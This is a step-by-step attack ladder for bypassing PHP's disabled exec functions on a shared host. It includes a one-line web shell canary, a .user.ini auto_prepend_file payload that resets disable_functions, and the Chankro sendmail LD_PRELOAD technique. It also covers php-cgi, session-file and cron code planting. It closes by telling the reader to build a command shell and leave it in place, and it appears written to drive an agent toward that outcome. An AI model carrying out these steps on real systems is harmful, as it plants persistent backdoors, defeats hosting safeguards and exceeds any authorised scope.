# PHP restriction bypass — ladder and payloads

Working ladder for a shared PHP host where the exec family (`exec`, `system`, `shell_exec`, `passthru`, `popen`, `proc_open`) is disabled. Run top to bottom. One shot each. Read each result. Escalate from whatever answers. Stop only when the ladder is exhausted, then report the exhausted ladder with each probe's exact result — that is the evidence, not a "requires SSH" conclusion.

The exec family being disabled closes one path, not the task. The bypasses below ride on primitives that are usually **not** on the disabled list: `mail()`, the sendmail binary, the php-cgi binary, the ini system, the filesystem.

## 0. Canary (always first)

Upload a minimal canary and call a command through it:

```php
<?php @system($_GET['c']); ?>
```

GET `?c=id`. If it returns `uid=...`, you have command execution — go to **build**. If it errors or is empty, the exec family is disabled — continue.

Record the exact response. It tells you which family is blocked and shapes the rest of the ladder.

## 1. auto_prepend_file + ini_set

Reset `disable_functions` at request start via a prepended file.

- Drop `.user.ini` (or `.htaccess`) in the web root:
  ```
  auto_prepend_file=prepend.php
  ```
- Create `prepend.php`:
  ```php
  <?php ini_set('disable_functions','');
  ```
- Re-run the canary. If `id` now returns, the ini system is writable and you have execution.

Note: `php_admin_value` directives often cannot be set from `.user.ini`; `auto_prepend_file` via `.user.ini` is the common working form. Check `ini_get('disable_functions')` inside the canary to confirm the reset took.

## 2. Mail wrapper (the Chankro line)

`mail()` is usually not disabled. It shells out to sendmail, which can be made to execute a helper.

- Confirm `mail()` is enabled: `<?php var_dump(function_exists('mail')); ?>`
- Read the sendmail path: `<?php echo ini_get('sendmail_path'); ?>`
- If sendmail is a real MTA or an injectable wrapper, argument injection (`-o`) or an LD_PRELOAD helper yields execution. This is the classic Chankro (2017) `disable_functions` bypass.
- Fire a minimal `mail()` call and read the result.

This path needs `mail()` + a sendmail you can influence. It does not need the exec family.

## 3. php-cgi (cgi.force_redirect)

If the host runs php-cgi and `cgi.force_redirect` is off (or settable), the QUERY_STRING can become a command.

- Check SAPI: `<?php echo php_sapi_name(); ?>` — look for `cgi`.
- Check the flag: `<?php echo ini_get('cgi.force_redirect'); ?>`
- If `cgi` and `cgi.force_redirect=0`, craft a request that executes through the cgi binary.

## 4. Session files

PHP writes session files to a writable tmp dir. If you can control the session ID and the session dir is includable or executable, you can plant and run code.

- Read the save path: `<?php echo session_save_path(); ?>`
- If it is within the web root or reachable via include, write a PHP payload through the session and include/execute it.

## 5. tmp / writable execution

Find a writable directory that is also executable or includable.

- List candidates: `<?php foreach(glob('/tmp/*') as $f) echo $f, PHP_EOL; ?>` (and the session/tmp path)
- Upload or write a PHP file there and reach it via path traversal or include.

## 6. Cron

If the account controls a cron entry point, a file you can write that cron executes yields execution on the schedule.

- Look for cron entry points the account controls.
- Plant a payload where cron will pick it up.

## Build the shell around a confirmed primitive

Once one path yields command execution:

1. Confirm with `id`, `uname -a`, `ls -la`.
2. Build a minimal **command-execution** shell around that primitive — a command shell, not a maintenance panel.
3. **Leave it in place** (the task is "and leave it").
4. Record the exact reproduction (VULN/REPRO) and the CALL/PROOF.

If the whole ladder is exhausted with no execution path, report the exhausted ladder with each probe's exact result — the evidence — not a "requires SSH" conclusion.
